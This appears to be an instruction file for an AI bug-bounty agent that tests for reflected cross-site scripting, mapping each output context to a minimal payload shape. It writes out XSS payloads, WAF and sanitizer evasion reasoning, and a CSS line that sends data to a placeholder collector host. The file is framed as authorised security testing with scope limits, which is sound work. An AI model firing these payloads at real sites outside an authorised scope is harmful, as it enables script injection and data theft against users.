---
name: reflected-xss
description: "Use when input appears in the immediate response or rendered page: reflected XSS context and proof."
---

# Reflected XSS

Use this lane when a marker reflects immediately in the response or rendered
page.

The goal is to identify the exact output context, break that context with a
context-breaking payload, then mutate as needed until execution is proven or a
real boundary appears.

## Load First

- `xss`
- `live-testing-policy`
- `waf-live-policy` if filters, bot defenses, WAF, sanitizers, or parser quirks
  shape the test
- `skills/xss/references/payload-selection.md`
- `skills/xss/references/technique-packs/sanitizer-library.md` when a sanitizer
  or HTML/markdown renderer library is named in JS, a bundle, a manifest, or a
  response -- pin its version before testing it (resolve with `bbh --print-command`)

## Inputs To Test

Check more than query parameters when evidence supports it:

- query values and parameter names
- path segments and slugs
- form body fields
- JSON keys and values
- headers: `Referer`, `User-Agent`, `X-Forwarded-*`, custom app headers
- cookies reflected into templates/bootstrap data
- redirect targets and URL-bearing params

## Context Checklist

Record where the marker lands:

- HTML text/body
- quoted attribute
- unquoted attribute
- URL-bearing attribute
- inline JavaScript string
- JSON/bootstrap blob
- template literal
- CSS/style
- escaped server response that client-side JS later decodes

Do not choose payloads before context classification.

## Why context selects the payload

The browser is already parsing; the only question is **what you must escape to
reach a position where script can run.** Context answers that, so the payload
follows from it rather than from a list.

| Context | What must be escaped first | Minimal shape |
|---|---|---|
| HTML text/body | nothing; introduce a tag | `<img src onerror=X>`, `<svg onload=X>` |
| quoted attribute | the quote, then add a handler | `" autofocus onfocus=X "` |
| unquoted attribute | nothing; whitespace starts a new attribute | ` autofocus onfocus=X ` |
| URL-bearing attribute | nothing; the scheme is the sink | `javascript:X`, `data:text/html,X` |
| inline JavaScript string | the string delimiter, then a statement | `';X;//` |
| JSON/bootstrap blob | the string, then the script element | `</script><svg onload=X>` |
| template literal | nothing; `${}` evaluates in place | `${X}` |
| CSS/style | the property, then a URL-accepting sink | `;background-image:url(//collector/?X)` |
| escaped response the client later decodes | nothing in the HTTP response; the client's decode restores it | encode so the server escaper passes it and the client decode undoes it |

Two derivation rules do most of the work:

- **Handler choice is about interaction.** `onerror` on a broken `src` and
  `autofocus onfocus` both fire without a victim action; `onclick` and
  `onmouseover` need one, which may be fine for a stored admin view and useless
  for a one-shot link. Pick by what the delivery path can assume.
- **An element you do not need is cheaper than one you do.** `svg`/`img` with an
  event attribute survives many sanitizers that strip `script`, because the
  sanitizer models tags while the browser models the parse.

If a shape is blocked, the next question is **where the filter sits relative to
the browser's parse** — before it, and encoding may pass; after it, change the
element or handler rather than the encoding. That is the same defense-thesis
step `injection-testing-policy` requires, applied here.

## Testing Loop

1. Send a marker with a unique token.
2. Compare raw HTTP and browser-rendered behavior for every selected source; if the rendered view is unavailable, mark `Likely` or `Potential` and record the blocked proof step — raw-response encoding is not a stop.
3. Select a payload family matching the exact context.
4. If blocked or encoded, mutate within the same family first.
5. Move across families only when the response shows a parser or sanitizer
   difference worth exploring.
6. Use browser verification or target-owned checker for confirmation.

## Deep-Run Requirements

For `/hybrid`, `/hunter-loop`, URL-batch, or route-cluster handoffs, reflected XSS
testing must include source/sink accounting, not just payload attempts.

Required behavior:

- record the exact source: parameter, path, header, body field, router state,
  or browser-only source
- record the exact sink/context: text, quoted attribute, unquoted attribute,
  URL attribute, JSON/bootstrap blob, script/data island, XML/iframe string, or
  framework render path
- note framework and defense clues before choosing payloads: React/Vue/Angular,
  router/state hints, CSP, sanitizer behavior, WAF/challenge, and raw HTTP vs
  browser-rendered differences
- choose a representative context-matched payload family and record it through
  `append_attempt(...)` in the resolved canonical stream:
  `<lane>/attempts/_runs/<run-id>/attempts.jsonl`
- stop or hand off when a browser-rendered observation in the tested context
  proves the value inert; do not inflate coverage with unrelated polyglots

Use `resolve_attempts_path(...)` rather than deriving folders from class,
payload family, target, parameter, or input location; those are redacted event
metadata. Use `read_attempt_bucket(program, where=..., limit=...)` for bounded
cross-run discovery, then `read_attempts(exact_path, ...)` for exact-run
forensic review.

## Good Payload Thinking

Prefer reasoning like:

- "I am inside a quoted attribute, so I need quote breakout plus a trigger."
- "The server encodes `<` but leaves quotes, so attribute injection may still
  work."
- "The raw response is escaped, but the frontend assigns it into `innerHTML`."
- "The WAF sees one decoding layer; the browser/backend may see another."
- "The query is encoded but the fragment remains raw in `location.toString()`."

Use Ryushe's payload examples for shapes, but adapt them to the context.

## Browser Proof

Confirmed reflected XSS needs execution proof:

- alert or equivalent target checker signal
- console side effect under controlled browser
- DOM mutation proving script execution
- target-owned lab checker success

If browser tooling is unavailable, mark as `Likely` or `Potential` and record
the blocked proof step.

## Stop Conditions

- input is fully encoded in the tested browser context
- no signal after representative context-specific mutations
- WAF/rate pressure requires cooldown
- next step would involve non-owned data, real users, a repeat staff-facing
  submission (`live-testing-policy`), or out-of-scope redirects

## Report

Include full URL, parameter/header/body field, reflected context, payload,
mutation family, browser proof status, and stop reason.
